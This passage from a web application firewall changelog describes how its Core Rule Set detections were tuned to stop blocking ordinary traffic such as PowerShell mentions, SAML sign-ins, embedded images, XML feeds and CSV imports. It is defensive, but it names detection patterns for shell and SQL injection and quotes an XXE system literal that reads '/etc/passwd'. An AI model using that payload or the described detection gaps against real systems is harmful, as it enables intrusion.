- **Case-insensitive systems.** Unix command names are case-sensitive. If your application runs shell commands on a file system that ignores case (macOS), a capitalized command with plain words as arguments is no longer counted by this rule.
- **Evidence.** The hit stays in the rule IDs, is listed in `prose_waived_rule_ids` and adds the `prose_unconfirmed` signal.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, which is on by default, also for existing policies. Setting it to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Texts that mention PowerShell are no longer refused (#325)


- **Mentions pass by default.** CRS 932120 looks for the word `powershell` and 420 PowerShell command names anywhere in an argument, so job advertisements, tickets and phrases such as "the new-item page" were refused. Prose confirmation now leaves this rule's weight out when no value can run a listed command.
- **Commands still block.** The weight counts as before when a listed name begins a value or stands behind a separator, a bracket, a quote or a redirection, directly or through a program that starts others (`start`, `sudo`, `cmd /c`), and when the text holds escapes, shell variables or options beside the name. Titles that begin with the word, such as `PowerShell basics`, are therefore still refused; `PowerShell: basics` and `PowerShell` alone pass.
- **Evidence.** The hit stays in the rule IDs, is listed in `prose_waived_rule_ids` and adds the `prose_unconfirmed` signal.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, which is on by default, also for existing policies. Setting it to `off` restores the previous behavior, together with the rest of prose confirmation.
)

#### URLs that end in a .com domain or e-mail address are no longer refused (#319)


- **Domains in paths pass by default.** CRS 920440 refuses restricted file extensions, and its list holds `.com` for DOS programs. URLs such as `/dns/zones/example.com` and `/users/dana@example.com` were refused, while the same URLs with `.org` passed. The new `managed_signatures.domain_confirmation` option (`on`, default, or `off`) does not count this rule when the path ends in a domain name or e-mail address.
- **Programs and other extensions still block.** The weight counts as before for the names of DOS programs (`command.com`), for paths through directories such as `cgi-bin` or `scripts`, for encoded names, and for every other extension, such as `example.com.sql` or `example.com.key`. A `.com` program under another name, in another directory, looks like a domain and is no longer refused by this rule.
- **Evidence.** The hit stays in the rule IDs, is listed in `domain_waived_rule_ids` and adds the `domain_confirmed` signal.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. Set `managed_signatures.domain_confirmation` to `off` to restore the previous behavior. In stacked policies, `off` in any of them applies.

#### Texts that mention HTTP/1.1 or HTTP/2 are no longer refused (#314)


- **Protocol versions in text pass by default.** CRS 921130 guards against response splitting and matches `http/` and a digit anywhere, so tickets, release notes and browser network error reports that name a version were refused. Prose confirmation now leaves this rule's weight out when the text cannot split a message.
- **Splitting still blocks.** That needs a line break. The weight counts as before when a line after the first begins like a header, a status line, a request or markup, when `HTTP/1.1` ends a line as in a request, when a line break is encoded, and for HTML documents, field names, headers and values above 64 KiB. A text with lines such as `Browser: Firefox` next to a version is therefore still refused.
- **Repeated parameters.** Prose confirmation now checks an argument once per request, however many values and rule hits it has.
- **Evidence.** The hit stays in the rule IDs, is listed in `prose_waived_rule_ids` and adds the `prose_unconfirmed` signal.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, which is on by default, also for existing policies. Setting it to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Complete HTML documents and HTML comments are no longer refused (#311)


- **Documents and comments pass by default.** Mail, page and report editors save whole documents (`<!DOCTYPE html><html>…</html>`) and leave comments such as `<!-- Header -->` or `<!--more-->` in the text. Several rules refused them (921130, 941100, 941130, 941180, 941250, 941260). Markup confirmation now accepts them when everything in the value is inert, and also accepts the `role` attribute.
- **Active content still blocks.** The document tags must come in their order and be closed. The weight counts as before for scripts, style sheets, links to files, event handlers, `<base>`, a `<meta>` tag that redirects, sets a cookie or policy or names another charset, for conditional, server-side include and data-binding comments, and for a document behind a line break or together with a status line, as in response splitting.
- **Evidence.** The hits stay in the rule IDs, are listed in `markup_waived_rule_ids` and add the `markup_confirmed` signal.
- **Upgrade note.** Part of `managed_signatures.markup_confirmation`, which is on by default, also for existing policies. Setting it to `off` restores the previous behavior, together with the rest of markup confirmation.

#### Message templates with quoted placeholders are no longer refused (#308)


- **Templates and translations pass by default.** CRS 942550 looks for JSON and array constants in SQL and also matches a quoted placeholder, so texts such as `<a href="{{url}}">`, `Could not open "{0}".` and `File '{name}' was not found.` were refused. Prose confirmation now leaves this rule's weight out when everything it matches in an argument is a quoted placeholder.
- **Array and JSON constants still block.** PostgreSQL reads `'{name}'` as an array. The weight counts as before when the text holds an SQL operator, a condition after a number or a string, or a parenthesis around the placeholder. Lists such as `{a,b}`, square brackets, JSON objects, field names, headers and values above 64 KiB also count as before. A template whose visible text holds a character such as `=` or `|` is therefore still refused.
- **Evidence.** The hit stays in the rule IDs, is listed in `placeholder_waived_rule_ids` and adds the `placeholder_confirmed` signal.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, which is on by default, also for existing policies. Setting it to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Error-tracking envelopes and other JSON lines sent as text/plain are inspected, not refused (#304)


- **Browser error reports pass by default.** Error-tracking SDKs send several JSON documents, one per line, as `text/plain`. Such a body was refused by rule 200100. When every line that is not blank is a complete JSON object or array, the lines are now inspected as one JSON array. A body with any other line, or from another site, is still refused.
- **Upgrade note.** Part of `managed_signatures.text_media_types`, which is on by default, also for existing policies. An application that reads `text/plain` bodies now receives JSON lines; `off` refuses them again, together with CSV, TSV and other plain text.

#### Field declarations move from the policy to the application (#301)


- **Rich-text field declarations are per-application state (schema 41: the API contract import carries 40 on main).** A declaration is now `{path_prefix, location, field_name, content_type}` on the application rather than `rich_text_fields` on the shared policy, so one application's editor fields no longer widen the request scoring of every other application sharing that policy. Applications with different declarations keep sharing one engine: waivers are computed per request from the site's declarations and the policy's switches, never compiled into the engine key (#236). New `application_declarations` table, `GET /api/application-declarations` and revision-guarded `GET`/`PUT /api/application-declarations/{id}` (audited as `application_declarations.saved`), a Field declarations panel and editor on the application page, and a Field declarations honour switch replacing the policy's rich-text textarea. A policy save that still carries `managed_signatures.rich_text_fields` is refused with a pointer to the new route.
- **Migration is decision-equivalent and idempotent.** Schema version 41 copies each policy's `rich_text_fields` to its assigned applications — a plain argument name becomes both a `form` and a `query` declaration, a `json.`-prefixed name becomes one `json` declaration (dotted names nest) — then strips the key from the policy; re-running the migration copies nothing. The policy keeps `declarations` (`on`, default, or `off`; `off` in any stacked policy applies) and `declaration_content_types` (allowlist, empty for all honoured).
- **Declarations ride configuration backup.** Export includes each site's declarations; import validates and normalizes them through the same rules as the API. Waived rules stay logged (`rich_text_waived_rule_ids`, `rich_text_waived` signal): 941100/941160/932235/932370 keep their weight waived on declared fields only, while script tags, event handlers, URL schemes and every other family still count.

#### Pasted pictures in editor saves no longer count as code execution (#300)


- **An editor save with a pasted picture passes by default.** Rich-text editors insert a pasted picture as `<img src="data:image/png;base64,...">`, and CRS read the Base64 blob as an attack: shell-command patterns by chance (932235, 932260) and script-looking substrings (941130, 941170), so every such save was refused. The inert-markup confirmation now accepts an `img src` that is one image data URL — PNG, JPEG, GIF or WebP, strict Base64, content that starts like the declared type, at most 32 KiB decoded, and no interpreter or markup tag in the content (SVG and `text/html` never qualify) — and does not count those four rules on a value that carries a confirmed picture whose text runs are plain prose without a data URL. The prose shape allows no shell metacharacter, attribute break-out or URL scheme and libinjection clears it, so a hit on the prose is the same word-in-text false-positive class sentence confirmation waives; a hit on the blob is matched against a magic-checked, code-screened image. A command in the text beside a picture fails the prose shape and keeps its weight.
- **What still blocks.** A command in the text beside a picture, SVG and `text/html` data URLs, data URLs in `href`, `srcset` or CSS, invalid Base64, a type that does not match the content, code appended to image bytes, and a data URL pasted as text all keep their weight. Every other rule still counts on these values.
- **Evidence.** The hits stay in the rule IDs and are listed in `markup_waived_rule_ids` with the `markup_confirmed` signal, under the existing `managed_signatures.markup_confirmation` setting (`on` by default; `off` in any stacked policy applies).

#### OData queries are no longer refused as database operators (#297)


- **OData clients work by default.** CRS 942290 reads `$filter`, `$top` and `$count` as MongoDB operators, and other SQL rules match functions and lists inside a filter (942100, 942151, 942190), so business APIs that use OData were refused. The new `managed_signatures.odata_confirmation` option (`on`, default, or `off`) does not count the SQL injection rules on OData options in the query string, in the URLs of a JSON batch, and on the path segment `$count`, when a strict parser accepts every value.
- **Attacks still block.** Text in string literals is inspected on its own. MongoDB operators, option names used inside other names or in a body, SQL, unknown functions and everything the parser does not accept count as before.
- **Evidence.** The hits stay in the rule IDs, are listed in `odata_waived_rule_ids` and add the `odata_confirmed` signal.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. An application that does not use OData can set `managed_signatures.odata_confirmation` to `off` to restore the previous behavior. In stacked policies, `off` in any of them applies.

#### Images sent as data URLs are no longer refused (#296)


- **Signatures, avatars and screenshots pass by default.** Signature pads, image croppers and feedback tools send pictures as `data:image/png;base64,…` in a form field or JSON value. CRS read the URL itself as a shell command (932235, 932260), a request forgery (934170) and script (941130, 941170), so every such request was refused. The new `managed_signatures.image_confirmation` option (`on`, default, or `off`) does not count the attack rules on an argument whose whole value is one PNG, JPEG, GIF or WebP data URL with valid Base64 and content that starts like the declared type.
- **Images that carry code still block.** The decoded content is searched for script markup and for PHP, ASP and JSP code, because PHP can run a data URL it is told to include. Fewer than one in a hundred compressed images resemble code by chance and are refused as before. SVG, other types, text around the URL and images inside HTML are inspected as before.
- **Evidence.** The hits stay in the rule IDs, are listed in `image_waived_rule_ids` and add the `image_confirmed` signal.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. An application that never expects images in fields can set `managed_signatures.image_confirmation` to `off` to restore the previous behavior. In stacked policies, `off` in any of them applies. The body limit is unchanged: at the default of 64 KiB, images up to about 45 KB fit.

#### config-backup import lint debt cleared (#292)


- The config-import path — request decoding, the transaction wrapper and every per-family importer (addresses, certificates, signature sets, sites, rules, policies, rule feeds, alerts, settings) — was rewritten into focused files with checked errors throughout, replacing the monolithic importer that carried the tracked lint findings. Import behavior is identical; existing import tests are unchanged and new tests cover rule re-import matching, missing alert channels, rule-feed subscription and rate-state settings restore.

#### Browser CSP reports and text/plain beacons are inspected, not refused (#286)


- **CSP reports and `navigator.sendBeacon` strings pass by default.** CRS 920420 refused `application/csp-report` and `text/plain`. CSP reports are now inspected as JSON. A `text/plain` body is inspected as JSON when it is JSON, otherwise as text and as form fields. A `text/plain` body that looks like another format (markup, broken JSON, multipart), or that a browser sends from another site, is still refused, now by rule 200100 with its own reason.
- **Upgrade note.** Applies to every policy with `managed_signatures.text_media_types` `on`, the default, and without an `allowed_content_types` list. Policies with such a list behave as before. An application that reads `text/plain` bodies now receives them; set `text_media_types` to `off` to refuse them again, together with CSV and TSV.

#### GraphQL variables named like database operators are no longer blocked (#276)


- **GraphQL requests with variables such as `$where`, `$in` or `$type` pass again with the detection pack on.** The pack's rules for database operators (600000, 600001) matched those names in the `query` argument and reached the default threshold alone. GraphQL confirmation now leaves these two rules out on a value that parses as a GraphQL document, as it already did for the matching CRS rule (942290). A `$` in any key of the JSON body keeps the weight. Operators in the request's `variables`, in string literals, in other fields and in text that is not valid GraphQL still count.
- **Evidence.** The hits stay in the rule IDs and are listed in `graphql_waived_rule_ids`.
- **Upgrade note.** Applies wherever `managed_signatures.graphql_confirmation` is `on`, the default. Set it to `off` to count every hit on GraphQL documents.

#### MCP tools publish real input schemas and name the offending field in argument errors (#267)


- **`simulate_rule_impact` describes every test payload field.** The `test_payloads` item schema now publishes `host`, `method`, `path`, `client_ip`, `headers`, `body`, `response` and `identity`, with `expected` as the verdict enum `allow, block, challenge, unroutable`, and rejects unknown fields — synthetic tests can be built from `tools/list` alone.
- **Fixed tool inputs are published.** `list_access_logs` exposes its filter keys with their types and bounds (`site_id`, `client_ip`, `blocked`, `status`, `rule_id`, `request_id`, `host`, `policy_id`, `path_class`, `min_risk_tier`, `from`, `to`, `limit`, `cursor`) and accepts a missing `input` as "no filters"; `activate_rule` publishes `{action, ttl_seconds}` with the 60–86400 second lifetime bound. Tools whose input is a management API payload or a RuleSpec keep the generic object schema: their shape is published by the management contract and `get_rule_schema`.
- **Argument decode errors name the offending field.** A misspelled top-level field is reported by name (`unknown field "test_payload"`), and a bad field inside a test payload is reported with the payload's index (`unknown field "hostname" in test_payloads[0]`), mirroring the management API's #129 decode hygiene. The generic tool wrapper reports `invalid tool arguments: <name>` and the simulation tool `invalid simulation input: <name>`.

#### SAML attributes named mail and values with an ampersand no longer count as shell commands (#255)


- **More sign-ins pass by default.** CRS read the markup around a value as shell syntax, so an attribute named `mail` or a department called `Sales & Service` was refused as command injection (932235). The values of a confirmed SAML message are now decoded and inspected one by one, like form fields, and the remaining markup is inspected as well.
- **No rule is waived.** Every detector runs on every part, and commands in names and values still block. A message with more than 256 different values is inspected as one text, as before.
- **Upgrade note.** Part of `managed_signatures.saml_confirmation`, which is on by default, also for existing policies; `off` restores the inspection of the whole message. Values are now also matched by rules that look at the start of a field, so SQL or a command that fills a whole attribute value can be refused where it passed before.

#### Upload file names with an apostrophe or semicolon are no longer refused (#252)


- **Names such as `Mary O'Neill.pdf` upload by default.** CRS 920120 refuses any upload whose file name contains an apostrophe or a semicolon. The new `managed_signatures.upload_name_confirmation` option (`on`, default, or `off`) does not count that rule on file names when every part header has the exact form browsers send and every such name is ordinary: apostrophes inside or directly after words, semicolons only before a number, and no file extension in front of either. Names that hide a second name or file type, or that carry SQL, shell or script text, count as before, and so do names with `=`, `&`, `"`, `\` or `%` beside an apostrophe or semicolon. Because 920120 was the only default rule that stopped SQL text in file names, confirmed names now also run through the CRS attack detectors.
- **Evidence.** The hit stays in the rule IDs, is listed in `upload_name_waived_rule_ids` and adds the `upload_name_confirmed` signal.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. An application that passes file names unescaped to a database or a shell should fix that, and can set `managed_signatures.upload_name_confirmation` to `off` to restore the previous behavior. In stacked policies, `off` in any of them applies.

#### Managed-signature engine scaling: shared engines, memory budget (#236)


- **Policy count is no longer an engine limit.** Managed-signature engines are keyed on the compile-relevant fields only (signature set, paranoia level, engine body/argument limits, media types, engine-level switches); mode, thresholds, rule exclusions (including scoped), allowed methods, allowed content types and the streaming window are applied per transaction, so policies that differ only in tuning share one engine. Engines compile on demand and evict least-recently-used inside a per-replica memory budget (`MANAGED_ENGINE_MEMORY`, default 4 GiB, range 64 MiB–64 GiB); a request for an evicted engine recompiles it, and while an engine compiles, Observe allows the request and Block answers 503 — inspection is never skipped. `MANAGED_ENGINE_LIMIT` and the save-time 409 configuration budget are gone: no save is refused for capacity, and `GET /api/policy-capacity` plus the policy editor report the memory budget, estimated bytes, engine count, evictions and recompiles as scale-out guidance (more memory or another replica). Snapshot caches store signature sets and validated options, not engines; the engine-count restore check is gone. Denials preserve their phase and status exactly (engine setup rules at request headers/body, inbound 949110 and outbound 959100 evaluations re-scored per transaction against each policy's threshold).
- **Upgrade note.** Set `MANAGED_ENGINE_MEMORY` (bytes) where `MANAGED_ENGINE_LIMIT` used to be tuned; the old variable is removed, and its value does not carry over. Every previously distinct configuration keeps its verdicts: an equivalence harness pins 20 policy shapes (27 probes) across the rework with unchanged fingerprints.
- **No policy-count cap.** The "at most 50 custom policies" limit is removed from policy creation and configuration import: the number of policies is bounded by hardware, not by a product cap, since policies no longer mint per-policy engines.

#### SAML sign-in through the POST binding is no longer blocked as XSS (#233)


- **SAML messages pass by default.** The Base64 inspection decodes `SAMLResponse` and `SAMLRequest`, and CRS then scored the XML envelope as XSS (941130 matches the word `xmlns`, 941100 reports the XML declaration), so every sign-in was refused with 403. When a strict parser confirms a SAML 2.0 message, the XML declaration and the known namespace declarations are left out of the inspected text.
- **No rule is waived.** Every detector still runs on the rest of the message. Messages with a document type, a comment, a processing instruction, a foreign namespace, a reference outside the message, or an XSLT or XPath transform are not confirmed and are inspected whole, as before.
- **Evidence.** The arguments are listed in `saml_confirmed_fields` and add the `saml_confirmed` signal.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. Set `managed_signatures.saml_confirmation` to `off` to restore the previous behaviour.

#### Task lists, multi-line notes and Boolean searches no longer count as SQL injection (#232)


- **Ordinary lists and notes pass by default.** Prose confirmation read one line of plain words only, so a checklist with "select", "delete" and "from" on different lines was blocked. It now accepts several lines, each with an optional `- ` or `- [ ]` marker, when libinjection clears every line and the whole text, with and without the markers.
- **Boolean searches with an exclusion pass by default.** `(cat OR dog) AND food NOT "grain free"` was blocked by libinjection's own rule (942100). Its SQLi hits are no longer counted when a strict grammar shows that the value cannot be valid SQL. Searches that could be valid SQL, such as `(red OR blue) AND shoes`, still block.
- **Evidence.** The hits stay in the rule IDs. Lists appear in `prose_waived_rule_ids`; searches appear in `search_waived_rule_ids` and add the `search_confirmed` signal.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. Set `managed_signatures.prose_confirmation_structured` to `off` to restore the previous behaviour.

#### Inert HTML in editor saves no longer counts as XSS (#231)


- **Ordinary CMS and editor saves pass by default.** CRS scores any `style` attribute (941100), any image or styled section (941160) and any HTML comment (941180) as XSS, so visual-editor, newsletter and WordPress block-editor saves reached the default threshold. The new `managed_signatures.markup_confirmation` option (`on`, default, or `off`) does not count those three rules on a request argument when a strict allowlist parser shows that the whole value is inert: only structural and text elements and images, listed attributes, `http`, `https`, `mailto` or same-site links, image files without a query, listed style properties with plain values, and WordPress block comments. Both the raw value and the text CRS matched after decoding must be inert. Anything else counts as before: scripts, event handlers, script URLs, forms, frames, SVG, `position` or `url()` styles, unquoted attributes, other comments, and values over 64 KiB or 4,000 tokens. Every other rule still counts on these values.
- **Evidence.** The hits stay in the rule IDs, are listed in `markup_waived_rule_ids` and add the `markup_confirmed` signal. A field declared in `rich_text_fields` keeps reporting `rich_text_waived`.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. An application that must refuse all HTML in its fields should set `managed_signatures.markup_confirmation` to `off`, which restores the previous behavior. In stacked policies, `off` in any of them applies.

#### Prose confirmation accepts percent-encoded prose in multipart and JSON values (#217)


- **An encoded sentence is waived like the same sentence as a query value.** Prose confirmation tested only an argument's raw value. Query and urlencoded-form values arrive decoded, but a multipart part or a JSON string from a client that percent- or plus-encoded the text does not. CRS's `urlDecodeUni` transformation decodes it and the SQLi/XSS regex rules match the words, while the waiver saw `%20` and declined, so "union was a great select" passed as `?q=` and blocked as a multipart field. Such a value now also qualifies when exactly one URL-decoding makes it plain prose with no `%` left; libinjection checks the decoded text, the 4 KiB bound applies to the raw value, and libinjection's own rules and every other family still count. Double-encoded values and values that are not prose after one decoding score as before.
- **Upgrade note.** This is on by default for every policy with prose confirmation on. To restore the previous behaviour for a policy, set `managed_signatures.prose_confirmation_decoded` to `off`. Cost on the in-process benchmark: within noise; the decoding runs only for values a 941/942 regex rule matched, once the threshold was reached.

#### request-path inspection closes and compares errors explicitly (#204)


- **Inspection error hygiene, first slice.** The request-path inspection lifecycle now states what happens to every error: the Coraza transaction and buffered-body closes in managed, decode and streamed-response inspection are written as explicit best-effort cleanup (`defer func() { _ = tx.Close() }()`), each with the reason the discarded close error has no handler (results are already collected, the transaction is discarded, the response is already written). The XML tokenizer and XML body processor compare sentinel errors with `errors.Is` instead of `==`/`!=`, so a wrapped `io.EOF` is recognized. No behavior change: the closes already ran, in the same order, and `encoding/xml` returns `io.EOF` unwrapped — the fixes make the existing intent checkable and lint-clean, part of the #202 stage-4 lint burn-down that #204 slices by area. Remaining request-path slices (rate state, bot challenge, the ACME challenge write) follow in later PRs.

#### request-path rate state, bot MAC and ACME write handle their errors (#204)


- **Inspection error hygiene, second slice.** The remaining request-path unchecked errors state what happens to them: closing a retired shared rate-state Redis client logs a warning instead of silently dropping a close failure that can signal a leaked connection (the client is discarded either way, so nothing else changes); the ACME challenge response write surfaces a mid-write failure with a warning instead of discarding it; the bot-cookie HMAC write is checked with `hash.Hash`'s documented never-errors contract commented, so a contract change surfaces instead of silently altering every issued cookie MAC; and the endpoint-rate key probe scans only bodies that parse, with the strict decode that follows still the sole reporter of malformed JSON — the same accept/reject outcomes with the intent explicit. No functional behavior change; slice 2 of the #202 stage-4 lint burn-down (#204), after the inspection slice (#227).

#### URL path segments inspected by the argument detectors (#194)


- **Injection in a path segment is scored like injection in a parameter.** At PL1 CRS runs its SQLi, XSS, RCE and template-injection detectors on arguments but only a few traversal and protocol rules on the URL path, so `/api/items/<payload>` passed where `?id=<payload>` blocked — while REST routers bind path segments to handler parameters. Each segment that carries syntax is now added to the main signature pass as an argument named `path.<n>` (its 1-based position; `%2F` stays inside its segment), with the same detectors, threshold, prose confirmation and exclusions; syntax-free segments (letters, digits, `_.:-`: slugs, ids, dates, file names) are skipped. A match adds the `path_signature` signal and a `path_fields` list naming the segments, never their values. More than 32 inspected segments, or one over 4 KiB, records inspection `path_limit` and rejects in Block.
- **Upgrade note.** On by default. A path segment with injection-shaped content (a route parameter carrying a SQL fragment, a template expression or shell metacharacters) can newly reach the threshold; review Observe-mode `path_signature` events before enforcing, and exclude a rule for one segment with a scoped exclusion naming `path.<n>` as its parameter. Revert with `managed_signatures.path_inspection: "off"`. Cost on the in-process inspection benchmark: none for a path whose segments are all syntax-free; about +0.3 ms for a path with two segments that carry syntax.

#### CSV and TSV request bodies inspected, not refused (#182)


- **CSV and TSV imports no longer block as false positives.** CRS does not list `text/csv` or `text/tab-separated-values` among allowed request content types, so 920420 refused every such import. With no matching body processor, Coraza also parsed the file as urlencoded, turning its lines into one argument name with line breaks that 921150 scored as header injection, while the cells were never inspected as values. An engine rule now accepts both media types and selects an Aegis body processor that exposes the document as one POST argument, `text_document`, so SQLi, XSS, command injection, traversal and the other CRS argument detectors inspect every cell. One argument rather than one per record keeps routine imports of thousands of lines within the argument limit. Content-Type parameters outside CRS's list (such as RFC 4180's `header=present`) are still refused by 920470, as before.
- **Cost.** The same as sending the file as one form field, which the baseline already accepts: about 0.25 MB/s of body per request on the reference benchmark (a 64 KiB import about 0.25 s). The policy's body limit bounds it.
- **Upgrade note.** This is on by default for every policy with managed signatures, including existing ones. To restore the previous behavior for a policy, set `managed_signatures.text_media_types` to `off`.

#### XML inspection hardening: PUBLIC-DTD strict option and tokenizer-error fallback (#171)


- **A strict option refuses PUBLIC no-subset DOCTYPEs that carry a system literal.** A PUBLIC DOCTYPE without an internal subset is recorded as `xml_public_dtd` and allowed by default — but the system literal is what a resolving parser fetches, indistinguishable from SYSTEM in effect, so a `file:///etc/passwd` literal rides a benign-looking plist DOCTYPE. The new `managed_signatures.xml_inspection_strict` option (`off`, default, or `on`) refuses such DOCTYPEs like SYSTEM; PUBLIC DOCTYPEs without a system literal keep the `xml_public_dtd` record and pass in both modes, preserving plist and legacy-XHTML compatibility.
- **The tokenizer-error fallback no longer misses DOCTYPEs.** When the XML tokenizer errors, the fallback checked only for `<!ENTITY` — a SYSTEM or PUBLIC DOCTYPE in the bytes after a malformed prolog was missed. The fallback now also scans the remaining bytes for DOCTYPE declarations and classifies them with the same rules (the strict option included); the existing `<!ENTITY` fallback behavior is unchanged.
- **Docs.** The XML inspection latency claim is reworded to the measured range (~+11–21% relative, ~20–35 µs absolute on the in-process inspection benchmark), and one sentence notes that non-UTF-8/16 encodings (EBCDIC, UTF-32) are opaque to the layer, mitigated by the unparseable-body denial unless that rule is excluded.

#### Standard XML media types parsed, not blocked (#165)


- **XML documents under their standard media types no longer block as false positives.** CRS's defaults accept only `text/xml`, `application/xml` and `application/soap+xml`; every other standard XML media type — the RFC 6838 `+xml` structured-syntax suffix (`image/svg+xml`, `application/rss+xml`, `application/atom+xml`, `application/xhtml+xml`, `application/mathml+xml`, …) and property lists (`application/x-plist`) — was refused by rule 920420, and when allowed fell into the urlencoded body processor where the raw markup itself scored as XSS (941100/941130/941160/942190). Managed signatures now accept these types and parse them with the engine's own XML body processor, so CRS inspects element content and attribute values instead: benign SVG icons, RSS 2.0 and Atom feeds, XHTML pages, MathML equations and property lists pass, while a script element, an event-handler attribute or injected image markup inside the same documents still blocks. The stock trio routes through the same reader, which also fixes standard RSS 2.0 feeds under `application/xml`: Coraza's stock reader applies an HTML auto-close element list that rejects balanced XML such as `<link>text</link>` as unparseable (engine deny 200002, HTTP 400). Namespace declarations (`xmlns`, `xmlns:*`) are bindings rather than attribute values — the XPath data model excludes them from the attribute axis — and are not inspected as attribute content, since a mandatory namespace URI such as `http://www.w3.org/1999/xhtml` contains the token `xhtml` that rule 941130 matches; prefixed data attributes (`xlink:href`, …) remain inspected. Element text qualifies for prose confirmation exactly like a request argument, so a sentence inside an XHTML page or feed item no longer scores as SQLi. Malformed XML still fails closed as an unparseable body (HTTP 400).
- **Upgrade note.** This is on by default for every policy with managed signatures, including existing ones. To restore the previous behavior for a policy, set `managed_signatures.xml_media_types` to `off`.

#### Technology-scoped guards and follow-mode deselection (#116)


- Catalogue rules may publish a `technology_scoped` flag with their `technology` labels. `php-multipart-request-guard` (revision 2) and `node-brotli-request-guard` (revision 3) ship scoped: they enforce only when a policy's `community_mitigations.technologies` lists a matching label and observe otherwise, so upload-dependent applications accept benign multipart/Brotli posts without disabling the guards. Following policies (including the shipped baseline) adopt the revised rules on their next successful sync and observe until the technology is selected; pinned policies keep their frozen snapshots until refreshed. Omitted `technologies` preserves the stored selection on update, and an explicit empty list clears it.
- Follow-mode policies record `deselected` rule IDs when a policy write submits `rule_ids` without an official rule. The deselection applies immediately, survives later syncs (no silent resurrection) and clears on re-selection. `POST /api/rule-feeds/{id}/sync` now summarizes the outcome with `policies_updated` and `rules_deselected` alongside `synced`, and the policy editor exposes an **Application technologies** field. [Policies](docs/policies.md), [rule feeds](docs/rule-feeds.md).

#### Trimmed investigation responses: snapshot opt-in and history summaries (#114)


- **The frozen policy snapshot no longer dominates request investigation responses.** `GET /api/access-logs/{id}` and the MCP `get_request_details` tool omitted nothing from the recorded policy spec, so a single investigation response could be megabytes with ~97% of it the snapshot. The response now omits `policy_snapshot` by default — the `event` field still names the policy and its revision, and the matched custom rules keep their recorded definitions, so drafting an exception needs nothing more. Pass `?include_policy_snapshot=true` (REST) or `include_policy_snapshot:true` (MCP tool input) for the full snapshot; the dashboard passes the flag where it renders the recorded definition.
- **Revision histories gained a summary form and a limit.** `GET /api/policies/{id}/history` and `GET /api/rules/{id}/history` accept `limit` (1–100, default 20; malformed values return 400) and `summary=true`, which omits full specs and reports each revision's top-level fields that changed relative to the previous one (`changed`; `null` for the oldest recorded revision). Policy summaries return `{revision,actor,at,changed}`; rule summaries return `{id,enabled,expires_at,at,actor,changed}`. The default full-spec form is unchanged.
- **Upgrade note.** Read-only behavior change: agents that parsed `policy_snapshot` from the default `get_request_details` response must pass the new option (or read the revision from the event and fetch the policy); everything else in the response is unchanged, and no detector, threshold or protection setting is affected.

### Fixed

#### Rules page and agents report when an assigned policy replaces a standalone rule (#796)

- **Rules page.** The list, the details and the confirmation before activation say when a rule is not in use because its application uses a policy, name that policy, and say what to do: add the rule to the policy. The notice after activation says the same. No rule or policy behaves differently.
- **Agents.** `GET /api/rules`, MCP `list_rules` and `POST /api/rules/{id}/activate` report `effective`, `effective_scope`, `effective_source`, `effective_reason` and `effective_policies`.

#### Request details name managed rules when the detection pack is active (#605)


- **Detection-pack matches resolve to named rules.** A request blocked under a detection-pack policy records the derived set identifier `<set>+pack:<digest>`, which request details did not resolve, so `managed_rules` came back empty and `managed_metadata` read `unavailable`. Request details now resolve the curated rules from the stored set and append detection-pack rule metadata while that pack revision is loaded; the response reports the pack part in `managed_pack_metadata` as `available`, `unavailable` or `not_recorded`.
- **Older pack revisions keep the curated rules.** A row recorded with a pack revision that is no longer loaded still resolves the curated rules and reports `managed_pack_metadata: "unavailable"` instead of losing all metadata.
- **The signature rules route accepts the recorded identifier.** `GET /api/signature-sets/{id}/rules` resolves the derived `<set>+pack:<digest>` identifier an access row shows and reports `managed_pack_metadata`: `available` with the combined curated and detection-pack inventory while that pack revision is loaded, `unavailable` with the curated inventory for an older revision, and `not_recorded` for plain identifiers.
- **Dashboard.** Request details name the recorded detection-pack rules and say when the pack metadata of the recorded revision is unavailable; a curated or detection-pack match can draft a scoped exception from a detection-pack policy.
- **Evidence.** Engine tests block a request under a detection-pack policy and read its details and the recorded identifier through the signature rules route: curated and detection-pack rules carry name, category and severity, and after the pack drops the matched file the curated rule still resolves while pack metadata reads `unavailable`. The applications, policies, exceptions and investigation browser suites pass, and the request details dialog was checked at 1440 and 390 px in light and dark.

#### Pre-application requests carry location and appear as No matching application (#589)

- **Pre-application rows gain location.** Requests answered before they match an application — unknown hostname `421`, SNI/Host mismatch `421`, ACME HTTP-01 challenges and `configuration_unavailable` — now carry country, first-level region and local-network reference like routed rows when location data is loaded, with the lookup in the background log worker. Without loaded configuration or a location database the row is still written with an empty location; older rows keep their stored empty location and are not backfilled.
- **No matching application in live traffic.** The live-traffic totals carry these requests once as the separate `site_id` 0 entry with `site_name: "No matching application"`, and the event tail labels the same rows with that name. Application-scoped callers do not receive the entry or its events. Blocking decisions, responses and client addresses are unchanged.

#### The sentence check for rule 932235 reads each line as the rule does (#581)


- **Command weight is kept when command syntax surrounds the word.** Prose confirmation for CRS 932235 now reads a line the way the rule reads it before setting the word "time" aside, so a command on that line keeps its weight while ordinary sentences and plain HTML text still pass.
- **Evidence.** Hits that are not set aside stay in the rule IDs as before; confirmed sentences stay in `prose_waived_rule_ids` and carry the `prose_unconfirmed` signal.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default; setting it to `off` restores the previous behavior together with the rest of prose confirmation.

#### Policies saved with zero trap-path and canary-trip weights now show a notice (#564)

